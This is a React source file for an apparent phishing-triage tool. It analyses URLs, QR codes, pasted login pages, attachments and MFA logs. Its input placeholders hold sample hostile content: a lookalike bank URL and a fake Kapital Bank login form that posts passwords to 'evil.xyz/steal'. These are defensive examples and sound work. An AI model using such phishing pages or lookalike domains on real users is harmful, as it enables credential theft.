import { useRef, useState, type DragEvent } from "react";
import jsQR from "jsqr";
import {
  analyzeAttachment,
  analyzeLoginPage,
  analyzeMfaFatigue,
  analyzeUrl,
} from "../api";
import { FiveLayerResult } from "../components/FiveLayerResult";
import { ScanningBar } from "../components/animations/ScanningBar";
import type { UiLang } from "../i18n";
import type { BaseModuleResult, ScanRecord } from "../types";

export type PayloadSubTab = "url" | "qr" | "login" | "attachment" | "mfa";

interface PayloadTriageViewProps {
  activeSubTab: PayloadSubTab;
  onChangeSubTab: (tab: PayloadSubTab) => void;
  activeRecord: ScanRecord<BaseModuleResult> | null;
  lang: UiLang;
  animationsEnabled: boolean;
  onScanComplete: (rec: ScanRecord<BaseModuleResult>) => void;
}

export function PayloadTriageView({
  activeSubTab,
  onChangeSubTab,
  activeRecord,
  lang,
  animationsEnabled,
  onScanComplete,
}: PayloadTriageViewProps) {
  const [urlInput, setUrlInput] = useState("");
  const [htmlInput, setHtmlInput] = useState("");
  const [mfaLog, setMfaLog] = useState("");
  const [liveCheck, setLiveCheck] = useState(false);
  const [qrDecoded, setQrDecoded] = useState<string | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const canvasRef = useRef<HTMLCanvasElement | null>(null);

  const runUrlTriage = async (targetUrl: string, source = "url") => {
    if (!targetUrl.trim()) return;
    setLoading(true);
    setError(null);
    try {
      const rec = await analyzeUrl(targetUrl.trim(), liveCheck, source);
      onScanComplete(rec);
    } catch (err) {
      setError(err instanceof Error ? err.message : "URL analysis failed.");
    } finally {
      setLoading(false);
    }
  };

  const decodeQrBlob = async (objectUrl: string) => {
    setError(null);
    setQrDecoded(null);
    const img = new Image();
    img.onload = async () => {
      const canvas = canvasRef.current || document.createElement("canvas");
      canvas.width = img.width;
      canvas.height = img.height;
      const ctx = canvas.getContext("2d");
      if (!ctx) {
        setError("Canvas context unavailable.");
        return;
      }
      ctx.drawImage(img, 0, 0);
      const imageData = ctx.getImageData(0, 0, img.width, img.height);
      const code = jsQR(imageData.data, imageData.width, imageData.height);
      if (!code || !code.data) {
        setError("No readable QR code found in image.");
        return;
      }
      setQrDecoded(code.data);
      await runUrlTriage(code.data, "quishing_qr");
    };
    img.onerror = () => setError("Unable to decode image file.");
    img.src = objectUrl;
  };

  const handleAttachmentFile = async (file: File) => {
    setLoading(true);
    setError(null);
    try {
      const rec = await analyzeAttachment(file);
      onScanComplete(rec);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Attachment inspection failed.");
    } finally {
      setLoading(false);
    }
  };

  const handleRunLogin = async () => {
    if (!urlInput.trim() && !htmlInput.trim()) return;
    setLoading(true);
    setError(null);
    try {
      const rec = await analyzeLoginPage(urlInput.trim(), htmlInput);
      onScanComplete(rec);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Login page analysis failed.");
    } finally {
      setLoading(false);
    }
  };

  const handleRunMfa = async () => {
    if (!mfaLog.trim()) return;
    setLoading(true);
    setError(null);
    try {
      const rec = await analyzeMfaFatigue(mfaLog);
      onScanComplete(rec);
    } catch (err) {
      setError(err instanceof Error ? err.message : "MFA log parsing failed.");
    } finally {
      setLoading(false);
    }
  };

  const handleAttDrop = (e: DragEvent<HTMLDivElement>) => {
    e.preventDefault();
    const f = e.dataTransfer.files?.[0];
    if (f) void handleAttachmentFile(f);
  };

  const res = activeRecord?.result;
  const tech = res?.layers?.detection.technical_indicators;

  const extraEvidence = tech ? (
    <div className="overflow-x-auto border-t border-borderSubtle">
      <table className="w-full text-left text-[13px]">
        <tbody className="divide-y divide-borderSubtle">
          {Object.entries(tech).map(([k, v]) => (
            <tr key={k}>
              <th className="w-48 whitespace-nowrap py-2 pr-4 font-medium text-inkSecondary">{k}</th>
              <td className="break-all py-2 font-data text-xs text-inkPrimary">
                {Array.isArray(v) ? v.join(", ") || "-" : String(v ?? "-")}
              </td>
            </tr>
          ))}
        </tbody>
      </table>
    </div>
  ) : null;

  return (
    <div className="grid grid-cols-1 gap-8 lg:grid-cols-[360px_1fr] ll-page-enter">
      <canvas ref={canvasRef} className="hidden" />

      {/* Left pane */}
      <div className="space-y-4">
        <div className="grid grid-cols-3 gap-1 rounded-[6px] border border-borderSubtle bg-surface p-1">
          {(
            [
              { id: "url", label: "URL" },
              { id: "qr", label: "QR code" },
              { id: "login", label: "Fake login" },
              { id: "attachment", label: "Attachment" },
              { id: "mfa", label: "MFA log" },
            ] as const
          ).map((t) => (
            <button
              key={t.id}
              type="button"
              onClick={() => onChangeSubTab(t.id)}
              className={`rounded-[4px] py-1.5 text-xs font-medium transition-colors ${
                activeSubTab === t.id
                  ? "bg-raised text-inkPrimary"
                  : "text-inkSecondary hover:text-inkPrimary"
              }`}
            >
              {t.label}
            </button>
          ))}
        </div>

        {(activeSubTab === "url" || activeSubTab === "login") && (
          <div className="space-y-3">
            <div className="space-y-1.5">
              <label htmlFor="url-input" className="block text-xs font-medium text-inkSecondary">
                Target URL
              </label>
              <input
                id="url-input"
                type="text"
                value={urlInput}
                onChange={(e) => setUrlInput(e.target.value)}
                placeholder="https://kapitalbank.az.verify-login.xyz/auth"
                className="w-full rounded-[6px] border border-borderSubtle bg-surface px-3 py-2 font-data text-xs text-inkPrimary placeholder:text-inkMuted"
              />
            </div>

            {activeSubTab === "login" && (
              <div className="space-y-1.5">
                <label htmlFor="html-input" className="block text-xs font-medium text-inkSecondary">
                  Pasted login HTML (optional)
                </label>
                <textarea
                  id="html-input"
                  value={htmlInput}
                  onChange={(e) => setHtmlInput(e.target.value)}
                  rows={7}
                  placeholder="<title>Kapital Bank</title><form action='https://evil.xyz/steal'><input type='password'/></form>"
                  className="w-full rounded-[6px] border border-borderSubtle bg-surface p-2.5 font-data text-xs text-inkPrimary placeholder:text-inkMuted"
                />
              </div>
            )}

            {activeSubTab === "url" && (
              <label className="flex cursor-pointer items-center gap-2 text-xs text-inkSecondary">
                <input
                  type="checkbox"
                  checked={liveCheck}
                  onChange={(e) => setLiveCheck(e.target.checked)}
                  className="rounded border-borderSubtle bg-surface"
                />
                <span>Include DNS/TLS check (requires offline toggle OFF in Settings)</span>
              </label>
            )}

            <button
              type="button"
              disabled={loading || (!urlInput.trim() && !htmlInput.trim())}
              onClick={() => (activeSubTab === "url" ? void runUrlTriage(urlInput) : void handleRunLogin())}
              className="w-full rounded-[6px] bg-accent px-4 py-2 text-[13px] font-medium text-white hover:bg-accentHover disabled:cursor-not-allowed disabled:opacity-50"
            >
              {loading ? "Analyzing..." : activeSubTab === "url" ? "Analyze URL" : "Analyze login page"}
            </button>
          </div>
        )}

        {activeSubTab === "qr" && (
          <div className="space-y-3">
            <div className="rounded-[6px] border border-dashed border-borderSubtle bg-surface p-6 text-center">
              <p className="text-[13px] text-inkPrimary">Select a QR code image</p>
              <p className="mt-1 text-xs text-inkMuted">PNG or JPEG decoded locally without executing</p>
              <label className="mt-3 inline-block cursor-pointer rounded-[6px] bg-accent px-3.5 py-1.5 text-xs font-medium text-white hover:bg-accentHover">
                Choose QR image
                <input
                  type="file"
                  accept="image/png,image/jpeg,image/webp"
                  className="hidden"
                  onChange={(e) => {
                    const f = e.target.files?.[0];
                    if (f) void decodeQrBlob(URL.createObjectURL(f));
                  }}
                />
              </label>
            </div>
            {qrDecoded && (
              <div className="rounded-[6px] border border-borderSubtle bg-surface p-3">
                <div className="text-xs text-inkSecondary">Decoded payload</div>
                <div className="mt-1 break-all font-data text-xs text-inkPrimary">{qrDecoded}</div>
              </div>
            )}
          </div>
        )}

        {activeSubTab === "attachment" && (
          <div
            onDragOver={(e) => e.preventDefault()}
            onDrop={handleAttDrop}
            className="rounded-[6px] border border-dashed border-borderSubtle bg-surface p-6 text-center"
          >
            <p className="text-[13px] text-inkPrimary">Drop an attachment to inspect</p>
            <p className="mt-1 text-xs text-inkMuted">
              Static only: SHA-256, magic bytes, double extension, HTML smuggling, ZIP members
            </p>
            <label className="mt-3 inline-block cursor-pointer rounded-[6px] bg-accent px-3.5 py-1.5 text-xs font-medium text-white hover:bg-accentHover">
              {loading ? "Inspecting..." : "Choose file"}
              <input
                type="file"
                className="hidden"
                onChange={(e) => {
                  const f = e.target.files?.[0];
                  if (f) void handleAttachmentFile(f);
                }}
              />
            </label>
          </div>
        )}

        {activeSubTab === "mfa" && (
          <div className="space-y-3">
            <div className="space-y-1.5">
              <label htmlFor="mfa-log" className="block text-xs font-medium text-inkSecondary">
                Authentication log (CSV or JSON)
              </label>
              <textarea
                id="mfa-log"
                value={mfaLog}
                onChange={(e) => setMfaLog(e.target.value)}
                rows={10}
                placeholder={"timestamp,status,country,ip\n2026-12-07T02:10:00Z,denied,RU,185.220.101.4\n2026-12-07T02:11:00Z,denied,RU,185.220.101.4"}
                className="w-full rounded-[6px] border border-borderSubtle bg-surface p-3 font-data text-xs text-inkPrimary placeholder:text-inkMuted"
              />
            </div>
            <button
              type="button"
              disabled={loading || !mfaLog.trim()}
              onClick={() => void handleRunMfa()}
              className="w-full rounded-[6px] bg-accent px-4 py-2 text-[13px] font-medium text-white hover:bg-accentHover disabled:opacity-50"
            >
              {loading ? "Analyzing log..." : "Analyze MFA log"}
            </button>
          </div>
        )}

        <ScanningBar active={loading} label="Inspecting payload statically..." />

        {error && (
          <p role="alert" className="text-xs text-sevCritical">
            {error}
          </p>
        )}
      </div>

      {/* Right pane */}
      <div className="min-w-0 lg:border-l lg:border-borderSubtle lg:pl-8">
        {!activeRecord || !res ? (
          <div className="rounded-[6px] border border-borderSubtle bg-surface px-5 py-8 text-[13px] text-inkSecondary">
            Submit a URL, QR image, login page HTML, static attachment, or MFA auth log on the left.
          </div>
        ) : (
          <FiveLayerResult
            record={activeRecord}
            lang={lang}
            animationsEnabled={animationsEnabled}
            extraEvidence={extraEvidence}
          />
        )}
      </div>
    </div>
  );
}
